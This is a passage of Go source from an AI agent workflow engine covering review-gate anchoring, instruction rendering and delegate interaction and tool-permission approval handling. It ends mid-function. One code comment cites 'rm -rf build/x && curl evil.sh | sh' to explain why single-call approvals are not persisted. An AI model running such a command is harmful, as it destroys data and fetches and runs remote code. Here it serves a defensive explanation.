// humanPauseExtra assembles everything the studio needs on the pause
// payload: the author's instructions, plus the review range this gate
// covers.
func (e *Engine) humanPauseExtra(nodeID string, questions map[string]any, rs *runState) map[string]any {
	extra := e.humanInstructionsExtra(nodeID, questions, rs)
	scope := e.markReviewGate(rs, nodeID)
	if len(scope) == 0 {
		return extra
	}
	if extra == nil {
		extra = map[string]any{}
	}
	for k, v := range scope {
		extra[k] = v
	}
	return extra
}

// markReviewGate anchors the workspace at a human gate and returns the
// range the reviewer is being asked to approve: everything since the
// previous gate.
//
// Deriving the range from gates rather than from a declared node list is
// what makes it complete. A per-node range can only cover nodes that have
// boundary refs, which excludes subbots, fan-out branches and every
// specially-dispatched kind — precisely where pipelines put their
// implementation work. A gate-to-gate range is a workspace before/after,
// so nothing a run did can fall outside it; attributing files to
// individual nodes is then presentation, and what cannot be attributed is
// shown as such rather than lost.
//
// Unlike a node boundary this takes a REAL capture instead of aliasing
// the last one: a gate is rare, and the node before it may have been
// specially dispatched, in which case the remembered anchor was
// deliberately invalidated and aliasing would silently miss that node's
// work.
//
// Two backends, same contract:
//
//   - worktree: auto → git refs (refs/iterion/runs/<id>/gate/<seq>)
//   - in-place (default) → workspacetrack labels (gate:<seq>), which is
//     the only safe capture of the operator's live checkout and which
//     honours .iterionignore rather than .gitignore
func (e *Engine) markReviewGate(rs *runState, nodeID string) map[string]any {
	if e.workDir == "" {
		return nil
	}
	// Idempotent per (node, iteration): a review gate anchors when it
	// STARTS, so its companion judges the same range the human will see.
	// The pause then asks for the same anchor and must get the one already
	// taken, not a fresh capture with a moved head.
	key := fmt.Sprintf("%s@%d", nodeID, e.currentLoopIteration(nodeID, rs.loopCounters))
	if rs.gateAnchors == nil {
		rs.gateAnchors = map[string]int{}
	}
	if seq, ok := rs.gateAnchors[key]; ok {
		return reviewGateScope(rs.runID, seq, rs.isWorktree)
	}
	if rs.isWorktree {
		return e.markReviewGateGit(rs, nodeID, key)
	}
	return e.markReviewGateWorkspace(rs, nodeID, key)
}

func (e *Engine) markReviewGateGit(rs *runState, nodeID, key string) map[string]any {
	seq := nextReviewGateSeq(e.workDir, rs.runID)
	ref := store.ReviewGateRef(rs.runID, seq)
	commit, err := snapshotWorktree(e.workDir, ref)
	if err != nil {
		if e.logger != nil {
			e.logger.Warn("review gate: anchor %q: %v", nodeID, err)
		}
		return nil
	}
	if commit == "" {
		if out, uerr := runGitCombined(e.workDir, "update-ref", ref, "HEAD"); uerr != nil {
			if e.logger != nil {
				e.logger.Warn("review gate: anchor %q at HEAD: %v\noutput: %s", nodeID, uerr, out)
			}
			return nil
		}
	}
	rs.gateAnchors[key] = seq
	return reviewGateScope(rs.runID, seq, true)
}

func (e *Engine) markReviewGateWorkspace(rs *runState, nodeID, key string) map[string]any {
	if e.workspaceTracker == nil {
		return nil
	}
	seq := workspacetrack.NextGateSeq(e.workspaceTracker, rs.runID)
	label := workspacetrack.GateLabel(seq)
	snap, err := e.workspaceTracker.Capture(rs.runID, e.workDir, label)
	if err != nil {
		if e.logger != nil {
			e.logger.Warn("review gate: workspace anchor %q: %v", nodeID, err)
		}
		return nil
	}
	rs.lastWorkspaceSnapshot = snap.ID
	rs.gateAnchors[key] = seq
	return reviewGateScope(rs.runID, seq, false)
}

// reviewGateScope is the pause-payload shape describing a gate's range.
func reviewGateScope(runID string, seq int, worktree bool) map[string]any {
	scope := map[string]any{
		"review_gate_seq": seq,
	}
	if worktree {
		scope["review_head_ref"] = store.ReviewGateRef(runID, seq)
		if seq > 0 {
			scope["review_base_ref"] = store.ReviewGateRef(runID, seq-1)
		}
		return scope
	}
	scope["review_head_ref"] = workspacetrack.GateLabel(seq)
	if seq > 0 {
		scope["review_base_ref"] = workspacetrack.GateLabel(seq - 1)
	}
	return scope
}

// nextReviewGateSeq returns the next free gate number, read from git so a
// resumed run continues the sequence instead of restarting it.
func nextReviewGateSeq(workDir, runID string) int {
	prefix := strings.TrimSuffix(store.ReviewGateRef(runID, 0), "0")
	out, _, err := runGit(workDir, "for-each-ref", "--format=%(refname)", prefix)
	if err != nil {
		return 0
	}
	max := -1
	for _, line := range strings.Split(strings.TrimSpace(out), "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		if n, cerr := strconv.Atoi(line[strings.LastIndex(line, "/")+1:]); cerr == nil && n > max {
			max = n
		}
	}
	return max + 1
}

// humanInstructionsExtra resolves a human node's `instructions:` prompt
// against the paused node's questions (its resolved input) so the studio
// can show the operator the author's per-situation context instead of the
// generic "Reply to continue." fallback. Returns nil when the node has no
// instructions prompt — doPause then omits the field. The resolved text
// rides on the human_input_requested event, which is persisted in
// events.jsonl, so both the live WS path and a page reload (event refetch)
// surface it.
func (e *Engine) humanInstructionsExtra(nodeID string, questions map[string]any, rs *runState) map[string]any {
	node, ok := e.workflow.Nodes[nodeID]
	if !ok {
		return nil
	}
	hn, ok := node.(*ir.HumanNode)
	if !ok || hn.Instructions == "" {
		return nil
	}
	p := e.workflow.Prompts[hn.Instructions]
	if p == nil {
		return nil
	}
	text := e.renderHumanInstructions(p, questions, rs)
	if strings.TrimSpace(text) == "" {
		return nil
	}
	return map[string]any{"instructions": text}
}

// renderHumanInstructions substitutes a prompt body's {{...}} references
// against the paused node's questions (the {{input.*}} namespace) plus the
// run vars / outputs / artifacts. strings.NewReplacer does a single
// left-to-right pass that never re-scans substituted output, so a value
// that itself contains a "{{...}}" literal can't cascade into later refs.
func (e *Engine) renderHumanInstructions(p *ir.Prompt, questions map[string]any, rs *runState) string {
	if p == nil {
		return ""
	}
	if len(p.TemplateRefs) == 0 {
		return p.Body
	}
	pairs := make([]string, 0, 2*len(p.TemplateRefs))
	for _, ref := range p.TemplateRefs {
		val := e.resolveRef(ref, resolveScope{
			vars:      rs.vars,
			outputs:   rs.outputs,
			runInputs: questions,
			artifacts: rs.artifacts,
			rs:        rs,
		})
		pairs = append(pairs, ref.Raw, renderInstructionValue(val))
	}
	return strings.NewReplacer(pairs...).Replace(p.Body)
}

// renderInstructionValue renders a resolved reference value as
// Markdown-friendly text for the operator-facing instructions: scalars
// verbatim, scalar arrays as a bullet list, structured values as a fenced
// JSON block.
func renderInstructionValue(v any) string {
	switch val := v.(type) {
	case nil:
		return ""
	case string:
		return val
	case bool:
		if val {
			return "true"
		}
		return "false"
	case []any:
		// Any nested map/slice → render the whole array as a JSON block;
		// a flat scalar array → a Markdown bullet list.
		for _, it := range val {
			switch it.(type) {
			case map[string]any, []any:
				return jsonInstructionBlock(val)
			}
		}
		lines := make([]string, 0, len(val))
		for _, it := range val {
			lines = append(lines, "- "+fmt.Sprintf("%v", it))
		}
		return strings.Join(lines, "\n")
	case map[string]any:
		return jsonInstructionBlock(val)
	default:
		return fmt.Sprintf("%v", val)
	}
}

func jsonInstructionBlock(v any) string {
	b, err := json.MarshalIndent(v, "", "  ")
	if err != nil {
		return fmt.Sprintf("%v", v)
	}
	return "```json\n" + string(b) + "\n```"
}

// coerceAnswersToSchema converts string-typed human answers into the field
// types the node's output schema declares. `iterion resume --answer
// key=value` can only carry strings, so without this a `when approved`
// edge sees "true" (a string) and fails its bool check — the run dies with
// NO_OUTGOING_EDGE. Only string values are converted; anything already of
// the right Go type (a JSON --answers-file, or the studio's pre-coerced
// POST) passes through untouched.
func (e *Engine) coerceAnswersToSchema(humanNodeID string, answers map[string]any) map[string]any {
	hn, ok := e.workflow.Nodes[humanNodeID].(*ir.HumanNode)
	if !ok || hn.OutputSchema == "" {
		return answers
	}
	schema := e.workflow.Schemas[hn.OutputSchema]
	if schema == nil {
		return answers
	}
	for _, f := range schema.Fields {
		s, isStr := answers[f.Name].(string)
		if !isStr {
			continue
		}
		if v, ok := coerceStringToFieldType(s, f.Type); ok {
			answers[f.Name] = v
		}
	}
	return answers
}

// coerceStringToFieldType parses a CLI-supplied string into the Go value a
// schema field type expects. Returns ok=false (leaving the raw string in
// place) when the string isn't a clean instance of the type, so a bad
// --answer surfaces downstream rather than being silently zeroed.
func coerceStringToFieldType(s string, t ir.FieldType) (any, bool) {
	switch t {
	case ir.FieldTypeBool:
		switch s {
		case "true":
			return true, true
		case "false":
			return false, true
		}
		return nil, false
	case ir.FieldTypeInt:
		if n, err := strconv.Atoi(strings.TrimSpace(s)); err == nil {
			return n, true
		}
		return nil, false
	case ir.FieldTypeFloat:
		if f, err := strconv.ParseFloat(strings.TrimSpace(s), 64); err == nil {
			return f, true
		}
		return nil, false
	case ir.FieldTypeJSON, ir.FieldTypeStringArray:
		ts := strings.TrimSpace(s)
		if ts == "" {
			return nil, false
		}
		var v any
		if err := json.Unmarshal([]byte(ts), &v); err == nil {
			return v, true
		}
		return nil, false
	}
	return nil, false
}

// ---------------------------------------------------------------------------
// Delegate interaction handling
// ---------------------------------------------------------------------------

// maxInteractionDepth caps the number of consecutive interaction
// auto-responses for a single node within one run. Each ErrNeedsInteraction
// → handleNeedsInteraction → reInvokeBackend cycle increments depth; the
// guard fires before reaching the budget/iteration limits, surfacing a
// clear error rather than silently grinding on a runaway LLM that keeps
// re-asking. 5 is generous for legitimate multi-turn dialogues — most
// real interactions resolve in 1–2 rounds.
const maxInteractionDepth = 5

// errInteractionHandledInline is an execLoop-internal control-flow sentinel.
// When a node with interaction: llm / llm_or_human auto-answers, the inline
// path (handleNeedsInteraction → handleInteractionLLM → reInvokeBackend) drives
// the REST of the workflow to completion via its own execLoop and returns nil.
// execLoopRunNode converts that nil into this sentinel so the outer execLoop
// STOPS rather than falling through to execLoopAfterExec — which would
// re-process the current node with a nil output and re-run every downstream
// node a second time (overwriting outputs, emitting duplicate node_finished).
// execLoop translates it back to nil; it never escapes the engine.
var errInteractionHandledInline = errors.New("interaction handled inline")

// handleNeedsInteraction is called when a delegate or LLM signals it needs
// user input. The behavior depends on the node's InteractionMode:
//   - InteractionHuman: pause the workflow for human input
//   - InteractionLLM: auto-respond using the interaction model
//   - InteractionLLMOrHuman: LLM decides whether to respond or escalate
//
// depth tracks the number of consecutive auto-respond cycles for the
// current node. External callers pass 0; the recursive callsite in
// reInvokeBackend forwards depth+1.
func (e *Engine) handleNeedsInteraction(ctx context.Context, rs *runState, nodeID string, node ir.Node, ni *model.ErrNeedsInteraction, depth int) error {
	if depth > maxInteractionDepth {
		return e.failRunWithCheckpoint(rs, nodeID, fmt.Sprintf(
			"node %q exceeded interaction recursion depth (%d > %d) — backend kept escalating without converging",
			nodeID, depth, maxInteractionDepth))
	}
	// A tool-permission `ask` pause is inherently a human approval request:
	// pause regardless of the node's interaction: mode (the gate is its own
	// reason to pause — an agent/judge need not opt into interaction: to be
	// gated). Detected by the structured marker the gate stashes.
	if _, isPermission := ni.Questions[permission.InteractionMarkerKey]; isPermission {
		return e.pauseForBackendInteraction(rs, nodeID, ni)
	}
	// An await_answers tool escalation (ADR-081) has its own handling:
	// re-check the store first, and only pause when questions are
	// genuinely still pending.
	if _, isAwait := ni.Questions[delegate.AwaitPendingInteractionsKey]; isAwait {
		return e.handleAwaitEscalation(ctx, rs, nodeID, node, ni, depth)
	}
	switch nodeInteraction(node) {
	case ir.InteractionHuman, ir.InteractionAsync, ir.InteractionHumanOrHost:
		// interaction: async only changes the NON-blocking tools; a
		// blocking ask_user from such a node is a deliberate hard stop,
		// identical to interaction: human.
		//
		// human_or_host declares an ADDITIONAL source for the gate's answer
		// (the host), never a different pause. Leaving it out here would
		// send it to the default arm and fail the run on the one path — a
		// mid-turn ask_user — where the mode must change nothing at all.
		return e.pauseForBackendInteraction(rs, nodeID, ni)

	case ir.InteractionLLM:
		return e.handleInteractionLLM(ctx, rs, nodeID, node, ni, depth)

	case ir.InteractionLLMOrHuman:
		return e.handleInteractionLLMOrHuman(ctx, rs, nodeID, node, ni, depth)

	default:
		// InteractionNone should not reach here (executor wouldn't return ErrNeedsInteraction).
		return fmt.Errorf("runtime: node %q received interaction request but has interaction: none", nodeID)
	}
}

// handleInteractionLLM invokes the interaction model to auto-respond to the
// delegate's questions, then re-invokes the backend with the answers.
func (e *Engine) handleInteractionLLM(ctx context.Context, rs *runState, nodeID string, node ir.Node, ni *model.ErrNeedsInteraction, depth int) error {
	clawExec, ok := e.executor.(*model.ClawExecutor)
	if !ok {
		// Fallback to pause if executor doesn't support interaction LLM.
		return e.pauseForBackendInteraction(rs, nodeID, ni)
	}

	fields := interactionFields(node)
	answers, spend, _, err := clawExec.ExecuteHumanLLMForInteraction(ctx, nodeID, ni, fields)
	// This generation ends here on every outcome. Book its independent bill
	// before re-invoking the delegate or persisting a failure checkpoint.
	e.recordUnsettledNodeSpend(rs, nodeID, spend)
	if err != nil {
		return e.failRunWithCheckpoint(rs, nodeID,
			fmt.Sprintf("interaction LLM for node %q failed: %v", nodeID, err))
	}

	// Re-invoke the backend with the LLM-generated answers.
	return e.reInvokeBackend(ctx, rs, nodeID, node, ni, answers, depth, nil)
}

// handleInteractionLLMOrHuman invokes the interaction model to decide whether
// to auto-respond or escalate to a human. If the LLM sets needs_human_input=true,
// the run is paused for human input.
func (e *Engine) handleInteractionLLMOrHuman(ctx context.Context, rs *runState, nodeID string, node ir.Node, ni *model.ErrNeedsInteraction, depth int) error {
	clawExec, ok := e.executor.(*model.ClawExecutor)
	if !ok {
		return e.pauseForBackendInteraction(rs, nodeID, ni)
	}

	fields := interactionFields(node)
	answers, spend, needsHuman, err := clawExec.ExecuteHumanLLMForInteraction(ctx, nodeID, ni, fields)
	// An auto-answer and an escalation both consume a real generation.
	e.recordUnsettledNodeSpend(rs, nodeID, spend)
	if err != nil {
		return e.failRunWithCheckpoint(rs, nodeID,
			fmt.Sprintf("interaction LLM for node %q failed: %v", nodeID, err))
	}

	if needsHuman {
		// LLM decided it needs human input — pause.
		return e.pauseForBackendInteraction(rs, nodeID, ni)
	}

	// LLM auto-responded — re-invoke the backend.
	return e.reInvokeBackend(ctx, rs, nodeID, node, ni, answers, depth, nil)
}

// reInvokeBackend re-invokes the delegate backend with the LLM-provided
// answers merged into the node input. It uses the delegate's session ID
// for session continuity so the backend can resume where it left off.
//
// The prior interaction is also relayed via reserved keys so the executor can
// prepend it to the user prompt. Native ask_user gets its historical scalar
// framing; arbitrary `_interaction_questions` maps need the same continuity,
// otherwise their answers exist in the checkpoint/input but are invisible to
// a prompt that did not explicitly reference the model-chosen field names.
func (e *Engine) reInvokeBackend(ctx context.Context, rs *runState, nodeID string, node ir.Node, ni *model.ErrNeedsInteraction, answers map[string]any, depth int, claim *store.ToolApprovalClaim) error {
	run := rs.delegateHandoffRun
	pending := run != nil && run.ResumePauseHandoff != nil

	fail := func(cause error) error {
		if claim == nil {
			return e.failRunErrWithCheckpoint(rs, nodeID, cause)
		}
		var rtErr *RuntimeError
		if errors.As(cause, &rtErr) {
			copy := *rtErr
			rtErr = &copy
		} else {
			rtErr = wrapNodeFailure(nodeID, cause.Error(), cause)
		}
		writeCtx, cancel := context.WithTimeout(context.WithoutCancel(rs.ctx), resumeParkWriteBudget)
		defer cancel()
		code, err := store.AsToolApprovalSpender(e.store).FailOwnedToolApproval(writeCtx, rs.runID, *claim,
			buildCheckpoint(rs, nodeID), e.recordedFailureText(rtErr.Message), recordedCode(rtErr, cause))
		if err != nil {
			return errors.Join(cause, fmt.Errorf("runtime: persist owned approval failure: %w", err))
		}
		if code == "" {
			return fmt.Errorf("%w: approval failure lost its resume claim", ErrResumeSuperseded)
		}
		rtErr.Code = code
		_ = e.emit(writeCtx, rs.runID, store.EventRunFailed, nodeID, map[string]any{
			"error": e.recordedFailureText(rtErr.Message), "code": string(code), "resumable": code != store.FailureAmbiguousEffect,
		})
		// The event first: the hook shares this write budget, and a slow
		// hold must not cost the run its run_failed event.
		e.resumablePark(writeCtx, code, rtErr)
		return rtErr
	}

	// CLOSE the stop window before re-invoking. This path does not go
	// through markPreNodeBoundary — the node never re-enters the dispatch
	// loop, it picks up mid-conversation — so without this the workspace
	// has no boundary between the pause and the NEXT node's, and every
	// file the agent writes after the operator answers falls inside the
	// interval the pause opened. A scoped rewind then reads that whole
	// interval as "changed while nothing was executing", leaves the
	// agent's own production on disk, and the replay meets it again.
	//
	// `pre:<node>:<iter>` already exists here by construction (the node
	// ran before it asked), so this records `resume:<node>:<iter>`.
	e.markPreNodeBoundary(rs, nodeID)
	// Build the input for re-invocation: original node input + answers.
	nodeInput := e.buildNodeInputRS(nodeID, rs.scope())
	for k, v := range answers {
		if k == permission.GrantInputKey || k == permission.RunGrantsInputKey || k == permission.ApprovalInteractionKey {
			continue // Only the runtime can supply permission grants.
		}
		nodeInput[k] = v
	}
	if q, ok := ni.Questions[delegate.AskUserQuestionKey]; ok {
		nodeInput[delegate.PriorAskUserQuestionKey] = q
		if a, ok := answers[delegate.AskUserQuestionKey]; ok {
			nodeInput[delegate.PriorAskUserAnswerKey] = a
		}
	} else {
		nodeInput[delegate.PriorInteractionQuestionsKey] = ni.Questions
		nodeInput[delegate.PriorInteractionAnswersKey] = answers
	}

	// Tool-permission approval: when the pause carried a permission marker,
	// the operator's answer is an authorization decision. Compute the grant
	// rule here (backend-agnostic) and pass it via GrantInputKey so the
	// executor adds it to the resolved policy — the agent's re-issued call
	// then passes the gate on both backends.
	// Only `allow always` joins the run's accumulated set. The `once`
	// form authorizes the single call the operator was shown — that is
	// exactly what the pause prompt promises, and the rule it produces is
	// argument-scoped, so persisting it would turn one approved
	// `Bash(rm -rf build/*)` into a standing rule that also matches
	// `rm -rf build/x && curl evil.sh | sh` for the rest of the run.
	// The once-grant therefore rides THIS re-invocation and no further.
	if marker, ok := ni.Questions[permission.InteractionMarkerKey]; ok {
		if tool, input, _, ok := permission.ParseMarker(marker); ok {
			answer, _ := answers[delegate.AskUserQuestionKey].(string)
			allow, always := permission.ParseAnswer(answer)
			if ni.Backend == delegate.BackendClaw {
				allow, always = permission.ParseExactApprovalAnswer(answer)
				// A claw pause checkpointed before exact approvals carries no
				// captured input: a plain "allow" cannot authorize the exact
				// call, and forwarding it would reach the model as a denial.
				// Name the answers that work instead.
				if allow && !always && len(ni.PermissionInput) == 0 {
					return fmt.Errorf("this claw pause was checkpointed before exact approvals: a plain \"allow\" cannot be honored safely — answer \"allow always\" to grant the tool, or \"deny\"")
				}
			}
			if allow && (ni.Backend != delegate.BackendClaw || always) {
				rule := permission.GrantRuleFor(tool, input, always)
				if always {
					if claim != nil {
						grants := cloneMap(rs.permissionGrants)
						if grants == nil {
							grants = make(map[string][]string)
						}
						if !slices.Contains(grants[nodeID], rule) {
							grants[nodeID] = append(slices.Clone(grants[nodeID]), rule)
						}
						won, err := store.AsToolApprovalSpender(e.store).GrantOwnedToolPermission(ctx, rs.runID, *claim, grants)
						if err != nil {
							return fmt.Errorf("runtime: save owned approval grant: %w", err)
						}
						if !won {
							return fmt.Errorf("%w: permission grant lost its approval resume claim", ErrResumeSuperseded)
						}
						rs.permissionGrants = grants
					} else {
						e.recordPermissionGrant(rs, nodeID, rule)
					}
				}
				// GrantInputKey keeps its original meaning: THIS pause was
				// approved. The resume framing reads it to tell the model
				// its call is now authorized, so it must stay empty on a
				// denial even when the run holds earlier grants.
				nodeInput[permission.GrantInputKey] = rule
			}
		}
	}
	// The node's accumulated `always` set is attached by
	// buildNodeInputRS above, so it also reaches an ordinary execution
	// and a loop re-entry — not just this re-invocation.

	// When the backend captured the LLM's conversation at the pause point
	// (claw), relay it through the executor so the Task carries
	// ResumeConversation/ResumePendingToolUseID/ResumeAnswer. The backend
	// then rehydrates the message history and continues the agent loop
	// instead of restarting from system+user prompts.
	if len(ni.Conversation) > 0 && ni.PendingToolUseID != "" {
		nodeInput[delegate.ResumeConversationKey] = ni.Conversation
		nodeInput[delegate.ResumePendingToolUseIDKey] = ni.PendingToolUseID
		if ni.CommandNarrowing != nil {
			if raw, err := json.Marshal(ni.CommandNarrowing); err == nil {
				nodeInput[delegate.ResumeCommandNarrowingKey] = raw
			}
		}
		if a, ok := answers[delegate.AskUserQuestionKey].(string); ok {
			nodeInput[delegate.ResumeAnswerKey] = a
		}
	}
	// The stranding fact stands on its own (a stranded pause whose
	// conversation never made the checkpoint still bars the resumed
	// crossing's captures), so it is injected outside the conversation
	// branch.
	if ni.SessionStranded {
		nodeInput[delegate.ResumeSessionStrandedKey] = true
	}

	if ni.SessionID != "" {
		nodeInput[delegate.SessionIDKey] = ni.SessionID
		// An id recovered from a pause is best-effort by construction:
		// the CLI transcript behind it lives on the host that ran the
		// node, and a human gate can outlive that host (a cloud resume
		// gets a fresh pod with an empty ~/.claude). Declaring it
		// droppable lets the executor degrade to a fresh session once,
		// loudly, instead of re-issuing `--resume <gone>` and failing the
		// node identically on every attempt for the rest of the run.
		nodeInput[delegate.SessionOptionalKey] = true
		// The fingerprint travels with the id, and REPLACES whatever the
		// edge carried: the pause's id is this node's own session, so an
		// upstream node's fingerprint left beside it would describe a
		// different session. Absent (a checkpoint written before the
		// field existed) means unknown, which is what the backend's fork
		// guard already treats conservatively.
		if ni.SessionFingerprint != "" {
			nodeInput[delegate.SessionFingerprintKey] = ni.SessionFingerprint
		} else {
			delete(nodeInput, delegate.SessionFingerprintKey)
		}
	}
	if ni.SessionStateRef != "" || rs.pauseSessionRef != "" {
		ref := ni.SessionStateRef
		if ref == "" {
			ref = rs.pauseSessionRef
		}
		e.hydratePauseSession(ctx, rs, nodeInput, ni.Backend, ni.SessionID, ref)
	}
	// Re-execute the node. The executor will use the session ID for
	// delegate re-invocation if the backend supports it.
	execCtx := e.ctxWithIteration(ctx, nodeID, rs.loopCounters)
	execCtx = e.execContext(execCtx, rs, nodeID)
	execStart := time.Now()
	var output map[string]any
	var err error
	if claim == nil {
		output, err = e.executeCorrectionInvocation(execCtx, rs, nodeID, rs.runID, node, nodeInput)
		if errors.Is(err, errCorrectionOwnershipLost) {
			return err
		}
	} else {
		output, err = e.executeWithResources(execCtx, rs, node, nodeInput)
	}
	ctx = model.WithoutExactClawApproval(ctx)
	stampNodeDuration(output, execStart)
	if err != nil {
		if errors.Is(err, ErrResumeSuperseded) {
			return err
		}
		// Check for another interaction request (recursive). depth+1
		// so the maxInteractionDepth guard in handleNeedsInteraction
		// fires before a runaway LLM chains escalations to budget
		// exhaustion.
		var needsInput *model.ErrNeedsInteraction
		if errors.As(err, &needsInput) {
			// Still not booked: the call parks again and the NEXT
			// re-invocation reports the session, exactly as the first one
			// deferred to this one.
			if claim != nil {
				return e.pauseForBackendInteraction(rs, nodeID, needsInput, claim)
			}
			return e.handleNeedsInteraction(ctx, rs, nodeID, node, needsInput, depth+1)
		}
		// Terminal, and the end of the chain the main loop's interaction exit
		// defers to: the call that raised ErrNeedsInteraction was deliberately
		// not booked because "its spend is the resumed call's to report" —
		// this IS the resumed call, so dropping the figure here loses both
		// sessions, not one. Booked before failRunWithCheckpoint, which
		// writes the checkpoint a resume reads its budget carry from.
		e.recordFailedNodeSpend(rs, nodeID, output)
		if ctxErr := ctx.Err(); claim == nil && pending && ctxErr != nil && !IsAmbiguousEffect(err) {
			return e.handleContextDoneWithCheckpoint(rs, nodeID, ctxErr)
		}
		return fail(wrapNodeFailure(nodeID,
			fmt.Sprintf("node %q re-invocation failed: %v", nodeID, err), err))
	}

	// Validate before committing session state: a fresh correction call must
	// not replay an approved invocation, and a discarded invalid payload must
	// not leave a durable slot that describes it.
	var validationErr error
	if claim != nil {
		validationErr = e.validateNodeOutput(rs, nodeID, node, output)
	} else {
		output, validationErr = e.correctAndValidateNodeOutput(ctx, rs, nodeID, node, output)
	}
	if claim != nil {
		if err := e.recordAndDeferBudget(rs, nodeID, output); err != nil {
			return fail(err)
		}
	} else if err := e.recordBudget(rs, nodeID, output, pending); err != nil {
		return err
	}
	if pending {
		tokens, cost, iterations, elapsed, unpricedTokens, unpricedNodes, unreportedCalls := rs.budget.Snapshot()
		e.resumePauseBudget = &store.ResumePauseBudget{ResumePauseCostReadings: snapshotResumePauseCostReadings(rs, nodeID), BudgetTokensUsed: tokens, BudgetCostUSD: cost,
			BudgetIterationsUsed: iterations, BudgetElapsedNS: elapsed.Nanoseconds(), BudgetUnpricedTokens: unpricedTokens,
			BudgetUnpricedNodes: unpricedNodes, BudgetUnreportedCalls: unreportedCalls, CostUSDTotal: rs.costUSDTotal}
	}
	if validationErr != nil {
		if ctxErr := ctx.Err(); claim == nil && ctxErr != nil && errors.Is(validationErr, ctxErr) {
			return e.handleContextDoneWithCheckpoint(rs, nodeID, ctxErr)
		}
		return fail(validationErr)
	}

	cleanupSlot, err := e.preparePersistSlot(ctx, rs, node, output, claim != nil || pending)
	if err != nil {
		return err
	}
	if claim == nil && !pending && cleanupSlot != nil {
		cleanupSlot()
	}
	llm, hasLLM := node.(ir.LLMNode)
	clearPauseRef := !hasLLM || llm.GetSession() != ir.SessionPersist
	if clearPauseRef && !pending {
		if claim == nil {
			e.clearPauseRefAfterSuccess(ctx, rs, nodeID)
		} else {
			rs.pauseSessionRef = ""
		}
	}

	// Store the output and continue execution normally.
	rs.outputs[nodeID] = output

	// Persist artifact if node has publish.
	if pub := nodePublish(node); pub != "" {
		version := rs.artifactVersions[nodeID]
		artifact := &store.Artifact{
			RunID:    rs.runID,
			NodeID:   nodeID,
			Version:  version,
			Data:     output,
			Contract: e.artifactContractFor(nodeID, node, version, rs),
		}
		if err := e.store.WriteArtifact(ctx, artifact); err != nil {
			return fmt.Errorf("runtime: write artifact: %w", err)
		}
		rs.artifactVersions[nodeID] = version + 1
		rs.artifacts[pub] = output
		rs.artifactOwners[pub] = nodeID
		rs.artifactRevisions[pub] = store.ArtifactRevisionRef{NodeID: nodeID, Version: version, ContractLogicalRef: pub}
		_ = e.emit(rs.ctx, rs.runID, store.EventArtifactWritten, nodeID, map[string]any{
			"publish": pub,
			"version": version,
		})
	}

	// Emit node_finished.
	nodeFinishedData := buildNodeFinishedData(e.sanitizeOutputForEvent(node, output))
	if err := e.emit(rs.ctx, rs.runID, store.EventNodeFinished, nodeID, nodeFinishedData); err != nil {
		return err
	}
	if e.onNodeFinished != nil {
		e.onNodeFinished(rs.ctx, rs.runID, nodeID, output)
	}

	// An approved invocation needs a checkpoint that starts at its successor,
	// not at the node whose side effects may already have landed. A pending
	// delegate handoff defers too: its successor checkpoint is committed
	// atomically by finishResumePauseHandoff below.
	if claim == nil && !pending {
		if err := e.store.SaveCheckpoint(rs.ctx, rs.runID, buildCheckpoint(rs, nodeID)); err != nil {
			e.logger.Error("failed to save checkpoint after re-invocation of node %q: %v", nodeID, err)
		}
	}

	nextNodeID, err := e.selectEdgeRS(rs, nodeID, output)
	if err != nil {
		return fail(err)
	}
	if pending {
		// Keep the original delegate checkpoint until the successor is durable.
		// In particular, do not delete its session blob before the atomic write.
		ref := rs.pauseSessionRef
		if clearPauseRef {
			rs.pauseSessionRef = ""
		}
		original := rs.delegateHandoffCheckpoint
		rs.delegateHandoffCheckpoint = nil
		if err := e.finishResumePauseHandoff(ctx, run, buildCheckpoint(rs, nextNodeID)); err != nil {
			rs.delegateHandoffCheckpoint = original
			return err
		}
		delete(rs.retrySessionCosts, nodeID)
		if cleanupSlot != nil {
			cleanupSlot()
		}
		if clearPauseRef {
			e.deleteSessionBlob(ctx, rs.runID, ref)
		}
		if rs.budget != nil {
			e.drainOverrides(rs)
			if exc := rs.budget.takeExceeded(); exc != nil {
				if err := e.graceOrFailBudget(rs, nextNodeID, exc); err != nil {
					return err
				}
			}
		}
	}

	if claim != nil {
		spender := store.AsToolApprovalSpender(e.store)
		won, err := spender.CommitToolApprovalContinuation(ctx, rs.runID, *claim, buildCheckpoint(rs, nextNodeID))
		if err != nil {
			return fmt.Errorf("runtime: commit approval continuation: %w", err)
		}
		if !won {
			return fmt.Errorf("%w: approval continuation lost its resume claim", ErrResumeSuperseded)
		}
	}
	loopErr := e.execLoop(ctx, rs, nextNodeID)
	e.evictRunSessions(rs.runID, loopErr)
	return loopErr
}

// interactionFields extracts InteractionFields from a node that supports them.
func interactionFields(node ir.Node) ir.InteractionFields {
	switch n := node.(type) {
	case *ir.AgentNode:
		return n.InteractionFields
	case *ir.JudgeNode:
		return n.InteractionFields
	case *ir.HumanNode:
		return n.InteractionFields
	default:
		return ir.InteractionFields{}
	}
}

// pauseForBackendInteraction creates an interaction record and pauses the
// workflow, saving the backend's session ID for re-invocation on resume.
func (e *Engine) pauseForBackendInteraction(rs *runState, nodeID string, ni *model.ErrNeedsInteraction, claims ...*store.ToolApprovalClaim) error {
	var claim *store.ToolApprovalClaim
	if len(claims) != 0 {
		claim = claims[0]
		if ni.Backend != delegate.BackendClaw || len(ni.Conversation) == 0 {
			return &RuntimeError{Code: ErrCodeAmbiguousEffect, NodeID: nodeID, Message: "approved invocation has no durable conversation to resume"}
		}
	}
	eventExtra := map[string]any{
		"source":  "delegate",
		"backend": ni.Backend,
	}
	pi := pauseInfo{
		BackendSessionID:          ni.SessionID,
		BackendSessionFingerprint: ni.SessionFingerprint,
		BackendName:               ni.Backend,
		BackendConversation:       ni.Conversation,
		BackendPermissionInput:    ni.PermissionInput,
		BackendPendingToolUseID:   ni.PendingToolUseID,
		BackendSessionStranded:    ni.SessionStranded,
		ApprovalClaim:             claim,
	}
	if ni.CommandNarrowing != nil {
		if raw, err := json.Marshal(ni.CommandNarrowing); err == nil {
			pi.BackendCommandNarrowing = raw
		}
	}
	if len(ni.SessionStateBlob) > 0 {
		ref := newSessionRef()
		if err := e.putSessionBlob(rs.ctx, rs.runID, ref, ni.SessionStateBlob); err != nil {
			if e.logger != nil {
				e.logger.Warn("persist: put pause blob: %v", err)
			}
		} else {
			pi.BackendSessionStateRef = ref
		}
		ni.SessionStateBlob = nil
	}
	oldPause := rs.pauseSessionRef
	rs.pauseSessionRef = pi.BackendSessionStateRef
	if _, isAwait := ni.Questions[delegate.AwaitPendingInteractionsKey]; isAwait {
		pi.Kind = store.InteractionKindAwait
